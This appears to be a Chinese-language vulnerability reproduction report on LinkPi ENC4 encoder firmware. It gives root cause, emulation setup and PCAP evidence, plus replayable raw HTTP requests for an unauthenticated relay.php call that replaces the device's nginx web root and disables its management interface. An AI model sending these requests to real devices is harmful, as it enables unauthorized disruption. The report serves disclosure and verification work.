# VULN-relay-developerconf-webroot-switch —— LinkPi ENC4 (SS528V100) 20260930 `relay.php` 未认证 `conf/updateDeveloperConf` 开启开发者模式并替换 nginx Web 根目录（ENC4 管理界面/API 被替换为 LCD 项目前端，设备持久进入 developer 模式）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC4（SigmaStar SS528V100，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:63211e5d9cbbd1061363c4e3ef610434c6fa87849c8a354d392dc55ae788ef86`）
- 组件：`/link/webflex/link/ctx/conf.php` `Conf::updateDeveloperConf()` + `/link/script/shell/mk_nginx_dev.sh`
- 根因：
  - `relay.php` 未鉴权派发（CVE-2026-155911 同源），`Conf::updateDeveloperConf` 无鉴权可达：参数 `enable`/`current` 原样写入 `/link/script/config/developer.json`，并在写入前 `exec("/link/script/shell/mk_nginx_dev.sh")`。
  - `mk_nginx_dev.sh` 按 `developer.json` 的 `current` 读 `/link/script/project/<current>/project.json`，渲染 `/usr/nginx/conf/script.conf`；与 `/usr/nginx/conf/web.conf` 不同即覆盖 `web.conf`（并把 `script_rtmp.conf` 覆盖到 `rtmp.conf`），然后 `nginx -p /usr/nginx -s reload`。
  - `developer.json` 的写入在 `exec(mk_nginx_dev.sh)` 之后，所以第一次调用按旧值（出厂 `enable=false,current=EncoderJS`；`/link/script/project/EncoderJS/webflex` 不存在 → 不生成替换）不生效；第二次调用才按第一次写入的 `current=LCD` 生成配置并 reload。
- 触发：未认证 `POST /link/relay.php`，body `{"url": "conf/updateDeveloperConf", "data": {"enable": true, "current": "LCD"}}`（连发两次）→ 第二次后 nginx reload，`web.conf` 根目录从 `/link/webflex` 变为 `/link/script/project/LCD/web`。
- 可观察现象（实测）：
  - 对照（调用前）：`GET /login.php` 200，9,132 字节，`/link/webflex` 登录页（含 `width: 350px`、`vue.hooks.js`）；`GET /link/monitor.php` 200 JSON error；`GET /dashboard.php` 302 `/login.php`。
  - 第 1 次调用返回 `保存成功`，`GET /login.php` 仍是 webflex 页；第 2 次调用返回 `保存成功` 后 `GET /login.php` 200，7,739 字节，LCD 项目登录页（含 `width: 380px`、`ignore.ele.plugin.js`）。
  - `GET /link/monitor.php` 404、`GET /dashboard.php` 404（ENC4 管理界面与 API 入口不再被提供）；1 秒后重取 `/login.php` 仍是 LCD 页面。
- 证据：`evidence/VULN-relay-developerconf-webroot-switch.pcap`（148 帧，sha256 `4c2844c3ee5fa081498bffe23e2be3835bbd3786b5fef07857ed258e77dee4fe`）、`poc/VULN-relay-developerconf-webroot-switch.py`、本报告
- 估计严重度：8.2（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:L；重启后 Encoder 等不再被拉起的影响见 §7，未在真机验证）

## 2. 前置条件与边界

- 需要的运行状态：nginx + php-fpm（镜像已起）；无需登录/会话/凭据。`mk_nginx_dev.sh` 依赖 vendor rootfs 自带的 `jq`，并要求 `ps -eo comm` 里能看到 `nginx`（真机即 nginx；容器内的等价处理见 §3「本轮改动」）。
- 需要的文件：`/link/script/config/developer.json`（出厂 `enable=false,current=EncoderJS`）、`/link/script/project/LCD/project.json` 与 `/link/script/project/LCD/web` 存在（出厂自带，rootfs 共 14 个内置项目）。
- 效果（实测）：未认证改变 nginx Web 根目录并持久化 `developer.json`（`enable=true,current=LCD`）。效果（静态阅读脚本，未在真机验证）：重启后 `/link/shell/app.sh` 第 186-215 行走 developer 分支，`default_programs` 不再包含 Encoder/Monitor/OLED/PTZ/PortCtrl/mqtt；`/link/shell/init/service.sh` 第 6 行改读 `/link/script/config/service.json`；`/link/shell/init/filesystem.sh` 第 67-95 行会对 LCD 项目 oem 目录下的文件做烧写。
- 与已交付条目的关系：共用 `/link/relay.php` 未认证派发器（CVE-2026-155911 同源），但方法/sink/效果不同：本条不写 webshell、不执行命令注入，而是由厂商脚本按开发者配置重写 nginx 配置（`VULN-relay-saveconfigfile-filewrite-rce`、`VULN-relay-rtmpconf-execpull-rce` 为各自独立 sink）。修 `relay.php` 鉴权可切断本条；只修 `saveConfigFile` 不影响本条。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc4-20260930.zip`（192,648,210 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc4-20260930.zip`）
  - zip sha256：`f4404a049c05318af44ac98a3f813df9ef59adc0034cebc22698b7ff52f44115`
  - 包内（`unzip -l`）除 `rootfs.ext4` 外还有 `kernel`（11,984,568 字节，sha256
    `fe2f2c6d9a82595f4436c639ceac771554336d886b0adf119866ed810d36dbdc`）、`u-boot.bin`
    （578,320 字节，sha256 `289381c25e55f736f3e68767badecd94b3fd02a040e2cde3454a3e375ac93c95`）、
    `record.ext4`（104,797,676 字节，sha256 `3e2e2b8bd76c19cc75bcf25b5643d9c8685adb18159fb4201ff854017d9b998d`）、
    `config`、`lcd.bin`、`logo.bin`、`logo.jpg`、`oled_update.bin`、`update.bin`、`update.jpg`
  - `rootfs.ext4`：392,808,408 字节，**Android sparse image v1.0**（magic `0xED26FF3A`），sha256
    `6e7d649300518a4f7fc7336d0f90694a5e0c272d2a9b6644485f0c5179bfbd2b`（块 4096 × 256000 块 → raw 1000 MiB）
  - 解 sparse：纯 Python 流式转换（`tools/sparse_to_raw.py`）→ raw ext4 1,048,576,000 字节，
    sha256 `4132f2dd61f02c60f8a8b93c55a49fc5ce6272f3fcc92cc968a255680eaeb3c3`
  - 抽文件：`debugfs -R "rdump /" <raw> <dir>`（e2fsprogs 1.47.4；macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 架构：**aarch64**（`/lib` 下 glibc 2.29；`/link/bin/NetManager` 等为 ARM aarch64 ELF，
    `/bin/busybox` 为动态链接 aarch64）
  - Web 栈（厂商原样）：nginx 1.22.1 + nginx-http-flv-module 1.2.4（内部 8888 的 `/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`，built May 19 2023），php-fpm 8.0.28
    （`-R` root，127.0.0.1:9000），webroot `/link/webflex`，nginx `/config/` alias → `/link/config/`，
    `/RPC`…`/RPC9` 反代到 127.0.0.1:6001/6002/6003/6004/7010/7020/7030/7040/7050
- **镜像**：`linkpi-enc4-ss528:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:63211e5d9cbbd1061363c4e3ef610434c6fa87849c8a354d392dc55ae788ef86`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样文件（未替换厂商二进制/配置）；
    `docker run -itdP <image>` 契约：仅 EXPOSE 80/tcp，宿主机随机端口，入口/健康检查用
    `/hostbin/busybox`（aarch64 静态）。
  - 入口 `/entry.sh`（`/hostbin/busybox sh /entry.sh`）：
    1. 建厂商 `init/filesystem.sh` 会建的运行目录（`/tmp/log /tmp/snap /tmp/hls /var/run
       /var/log /var/empty /var/spool/cron/crontabs /root/usb /usr/nginx/logs /usr/php/run`）；
    2. `$QEMU /usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（与 `service.sh` 一致）；
    3. 厂商 `/usr/nginx/sbin/nginx` 与 `/usr/php/sbin/php-fpm` 均为 UPX 3.94 加壳，在本机
       （Apple-silicon macOS 的 linux/arm64 Docker VM）原生执行会 SIGILL，因此由
       `/qemu-aarch64-static` 运行。入口先把厂商 nginx 改名为 `nginx.vendor`，在
       `/usr/nginx/sbin/nginx` 放 3 行 shim（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.vendor "$@"`）
       —— 这样 PHP 里 `exec('/usr/nginx/sbin/nginx -p /usr/nginx -s reload')` 这类同架构 execve
       也会跑通（`VULN-relay-rtmpconf-execpull-rce` 依赖它）。厂商二进制本身未改；
    4. 起 nginx、轮询端口就绪后 `tail -f /dev/null`。
  - 健康检查 `/healthcheck.sh`（interval 5s，start-period 60s）：`/hostbin/busybox wget -S -O /dev/null
    http://127.0.0.1/login.php` 并要求响应行 `HTTP/1.1 200`（不是只看端口；`verify-image.sh` 实测：
    `/login.php` 200、9,132 字节、title `LinkPi`）。
  - 未启动的服务：vendor `/link/shell/init.sh` / `app.sh` 不在入口里跑（与 ENC1 / ENC4S 交付一致）。
    未启动的 vendor daemon 由 PoC 在容器内按 `init.sh` 的启动方式手工拉起（`docker exec -d … /link/bin/NetManager`）；
    依赖 `app.sh` / `gpio.sh` / `update.sh` 的条目（rtty/onvif/gpio/update），PoC 在写入配置后由容器内
    `docker exec`（或等待 watcher）执行对应脚本。
- **与 ENC4S（SS524V100，本交付的迁移来源）的差异**：
  1. 芯片不同：SS528V100 / aarch64 / glibc 2.29（ENC4S 为 SS524V100 / ARM32 EABI5 / uClibc）；
     rootfs 同为 Android sparse ext4、raw 1000 MiB；
  2. `/link/webflex`（78 个 PHP）、`/usr/nginx/conf/web.conf`、`/link/shell`（除 `cron.sh`、
     `init/chip.sh` 外）与 ENC4S **逐字节一致**（`/link/webflex/link/relay.php` md5
     `49679cccf6860c9d75e3e23e1c1381e7`）→ Web 层 20 条 VULN 根因原样存在；
  3. 板级配置：`hardware.json` fac=`ENC4_SS528`、model=`ENC4`、chip=`SS528V100`，4 路 HDMI 输入
     （HDMI-A..D），`gpio.type=sysfs`、`gpio.name=gpio25_1`、`gpio.index=201`、
     `gpio.mux=bspmm 0x010FF0048 0x1000`；`group.json` type=`ENC4SP`；`version.json`
     sys=`5.4.0 build 20260930`；
  4. BusyBox 同为 **v1.31.1**（SS528 构建 2023-01-30）——`tar` 拒绝 tar 里的 symlink 成员；
  5. `/link/bin/Monitor` 存在（`app.sh` 的 `mk_mon_monitor` 对 `SS528V100` 不跳过）→
     `VULN-jsonrpc-null-deref-dos` 可复现；
  6. 其余 daemon 集合：Encoder/Logger/Monitor/NetManager/OLED/PTZ/PortCtrl/Scriptor/TFT +
     mqtt/sls/frpc/rtc + avahi/dbus + onvif（onvif_srvd / wsdd）；
  7. rootfs 还带其它同芯片机型的 fac 目录（`/link/fac/{C528V100,ENC2_SS528,ENC2V3,ENC4_SS528,ENC4SP,ENC5V2,ENC8}`），
     同一 rootfs 包被 SS528 系列机型共用。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像/固件改动；容器内用 qemu 副本 `/usr/nginx/nginx` 重启厂商 nginx（仍跑 `/usr/nginx/sbin/nginx.vendor`），使 `ps -eo comm` 显示 `nginx` 而不是 `qemu-aarch64-st`——真机进程名即 `nginx`，`mk_nginx_dev.sh` 的 `procExists nginx` 靠它决定走 reload 分支（容器内不改进程名时该判定会落空，脚本改去起第二个 master 并因端口占用失败）。容器内未启动 `/link/shell/init.sh` / `app.sh`。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc4_ss528_20260930 linkpi-enc4-ss528:20260930
PORT=$(docker port linkpi_enc4_ss528_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec linkpi_enc4_ss528_20260930 /hostbin/busybox sh -c 'cp /qemu-aarch64-static /usr/nginx/nginx; /usr/nginx/sbin/nginx -p /usr/nginx -s quit; i=0; while [ $i -lt 80 ]; do [ -f /usr/nginx/logs/nginx.pid ] || break; usleep 100000; i=$((i+1)); done; /usr/nginx/nginx /usr/nginx/sbin/nginx.vendor -p /usr/nginx'
# 等 ps -eo comm 出现 nginx（master+worker）且 /login.php 200 后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-developerconf-webroot-switch.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-developerconf-webroot-switch \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /login.php` | 200 |  |
| 31 | `GET /link/monitor.php` | 200 |  |
| 44 | `POST /link/relay.php` | 200 |  |
| 57 | `GET /login.php` | 200 |  |
| 72 | `POST /link/relay.php` | 200 |  |
| 85 | `GET /login.php` | 200 |  |
| 99 | `GET /login.php` | 200 |  |
| 115 | `GET /link/monitor.php` | 404 |  |
| 127 | `GET /dashboard.php` | 404 |  |
| 139 | `GET /login.php` | 200 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问管理后台入口 `GET /dashboard.php` → 302 `/login.php`

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-23cae6e57ce85bddec6484d8
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=df08fdc5d93a3df16f99fd720407d298; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /login.php` → 200，`/link/webflex` 登录页（9,132 字节，含 `width: 350px` / `vue.hooks.js`）

```http
GET /login.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-23cae6e57ce85bddec6484d8
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=cc3aa2280df33693932d870abd07aff8; path=/

<!doctype html>
<html lang="en">
<head>
    
<meta charset="utf-8">
<meta name="renderer" content="webkit"/>
<meta name="force-rendering" content="webkit"/>
<meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="google" content=…
```

### 第 3 步：对照：`GET /link/monitor.php` → 200 JSON error（该文件在 `/link/webflex/link/` 下，被当前 web root 服务）

```http
GET /link/monitor.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-23cae6e57ce85bddec6484d8
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=3669ace303c2a6ed744eb4db314a6612; path=/

{
    "data": "",
    "status": "error",
    "msg": "无效的请求地址"
}
```

### 第 4 步：触发 1：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf`（`enable=true,current=LCD`，写入 `/link/script/config/developer.json`）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 79
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-23cae6e57ce85bddec6484d8
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"enable": true, "current": "LCD"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=6f9a512279d37fec56e97a5dc4eabdc1; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

注：`updateDeveloperConf` 先 `exec(mk_nginx_dev.sh)` 再写 `developer.json`，所以本次调用跑脚本时读到的还是出厂值（`enable=false,current=EncoderJS`，其 `web.root=webflex` 在 `/link/script/project/EncoderJS/webflex` 不存在）→ 不生成替换。

### 第 5 步：对照：第 1 次调用后 `GET /login.php` 仍是 webflex 页（9,132 字节）

```http
GET /login.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-23cae6e57ce85bddec6484d8
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=50c2921a2752a9b963f3dceeed5682f9; path=/

<!doctype html>
<html lang="en">
<head>
    
<meta charset="utf-8">
<meta name="renderer" content="webkit"/>
<meta name="force-rendering" content="webkit"/>
<meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="google" content=…
```

### 第 6 步：触发 2：同一 `POST /link/relay.php` 再发一次 → 这次读到 `current=LCD`，`mk_nginx_dev.sh` 覆盖 `web.conf` 并 `nginx -s reload`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 79
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-23cae6e57ce85bddec6484d8
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"enable": true, "current": "LCD"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=7ead7304c9d502248184241cfe1597ff; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 7 步：轮询：`GET /login.php` 第 1 次仍返回 webflex 页（reload 尚未生效）

```http
GET /login.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-23cae6e57ce85bddec6484d8
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=244235febd1c4491c58b99aa49a8e530; path=/

<!doctype html>
<html lang="en">
<head>
    
<meta charset="utf-8">
<meta name="renderer" content="webkit"/>
<meta name="force-rendering" content="webkit"/>
<meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="google" content=…
```

### 第 8 步：轮询：`GET /login.php` 第 2 次 → 200，LCD 项目登录页（7,739 字节，含 `width: 380px` / `ignore.ele.plugin.js`）

```http
GET /login.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-23cae6e57ce85bddec6484d8
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=9d60bde2a1c97c766dbaeaf073c8ee91; path=/

<!doctype html>
<html lang="en">
<head>
    <meta charset="utf-8">
<meta name="renderer" content="webkit"/>
<meta name="force-rendering" content="webkit"/>
<meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="google" content="…
```

### 第 9 步：验证：`GET /link/monitor.php` → 404（Web 根已换成 `/link/script/project/LCD/web`，该文件不在其中）

```http
GET /link/monitor.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-23cae6e57ce85bddec6484d8
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 10 步：验证：`GET /dashboard.php` → 404（ENC4 管理页入口不再被提供）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-23cae6e57ce85bddec6484d8
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 11 步：持久性：1 秒后 `GET /login.php` → 200，仍是 LCD 项目登录页

```http
GET /login.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-23cae6e57ce85bddec6484d8
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=e384f2f911c6812ea17b56f977a7bc66; path=/

<!doctype html>
<html lang="en">
<head>
    <meta charset="utf-8">
<meta name="renderer" content="webkit"/>
<meta name="force-rendering" content="webkit"/>
<meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="google" content="…
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-developerconf-webroot-switch.pcap`：**148 帧**；sha256 `4c2844c3ee5fa081498bffe23e2be3835bbd3786b5fef07857ed258e77dee4fe`
- nonce：`RV-23cae6e57ce85bddec6484d8`（MANIFEST 同名；PCAP 原始字节出现 **11** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57869`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /login.php -> 200 /link/webflex page (width: 350px, vue.hooks.js): HTTP 200 len=9051 webflex_markers=True` |
| PASS | `control: GET /link/monitor.php -> 200 JSON error (API file served from /link/webflex): HTTP 200 body[:80]='{\n    "data": "",\n    "status": "error",\n    "msg": "无效的请求地址"\n}'` |
| PASS | `trigger 1: POST /link/relay.php conf/updateDeveloperConf (enable=true,current=LCD) -> 保存成功: HTTP 200 body[:80]='{\n    "data": "",\n    "status": "success",\n    "msg": "保存成功"\n}'` |
| PASS | `control: after call 1 GET /login.php still /link/webflex (mk_nginx_dev.sh read the old developer.json): HTTP 200 len=9051` |
| PASS | `trigger 2: POST /link/relay.php conf/updateDeveloperConf again -> 保存成功: HTTP 200 body[:80]='{\n    "data": "",\n    "status": "success",\n    "msg": "保存成功"\n}'` |
| PASS | `verify: GET /login.php -> LCD project page (width: 380px, ignore.ele.plugin.js): HTTP 200 len=7692` |
| PASS | `verify: GET /link/monitor.php -> 404 (web root replaced; file exists only in /link/webflex): HTTP 404 body[:60]='File not found.\n'` |
| PASS | `verify: GET /dashboard.php -> 404 (ENC4 management page no longer served): HTTP 404 body[:60]='File not found.\n'` |
| PASS | `verify: GET /login.php 1s later -> still LCD project page (persistent): HTTP 200 len=7692` |

- 说明：本条是纯配置变更、没有可经 `/config/` 读回的探测文件，也没有注入命令可写 `/proc/net/tcp`；判定依据是同机同一 URL 在触发前后的响应体切换（`/login.php` 由 webflex 登录页变为 LCD 项目登录页，`/link/monitor.php` 200→404、`/dashboard.php` 302→404）以及 1 秒后复取的持久性。触发请求是 `POST /link/relay.php`（未认证），两条返回均为 HTTP 200 `保存成功`。（§5 检查项表里的 `len=` 是 PoC 解码后的字符数（9,051 / 7,692），抓包里的 HTTP 响应体字节数为 9,132 / 7,739，见「关键步骤 HTTP 报文」各步响应。）

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；带命令注入或文件读回的条目在 §5 检查项里给出容器侧 `/proc/net/tcp` / PHP `REMOTE_ADDR` 读回（192.168.65.1，非回环）；纯配置变更的条目（如 developerconf 一条）无此读回。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可复核的现象（`/link/config/<probe>` 读回 `uid=0(root)`、webshell 回显，或触发前后响应体切换）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 重启后的设备行为（`app.sh` developer 分支不再拉起 Encoder/Monitor/OLED/PTZ/PortCtrl/mqtt、`service.json` 路径切换、oem 烧写）：只读脚本，容器内未实测重启（入口不跑 `init.sh`/`app.sh`）。
- `current` 指向其它 13 个内置项目、或先用 `saveConfigFile` 改写某个项目 `project.json` 的变体（本轮只测 `current=LCD`）。
- 真机上 nginx reload 的生效时延（容器内 < 1 秒）。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 厂商脚本：`/link/shell/app.sh`（186-215）、`/link/shell/init/service.sh`（1-9）、`/link/shell/init/filesystem.sh`（67-95）。
- 同源缺陷条目：`VULN-relay-saveconfigfile-filewrite-rce`、`VULN-relay-rtmpconf-execpull-rce`。
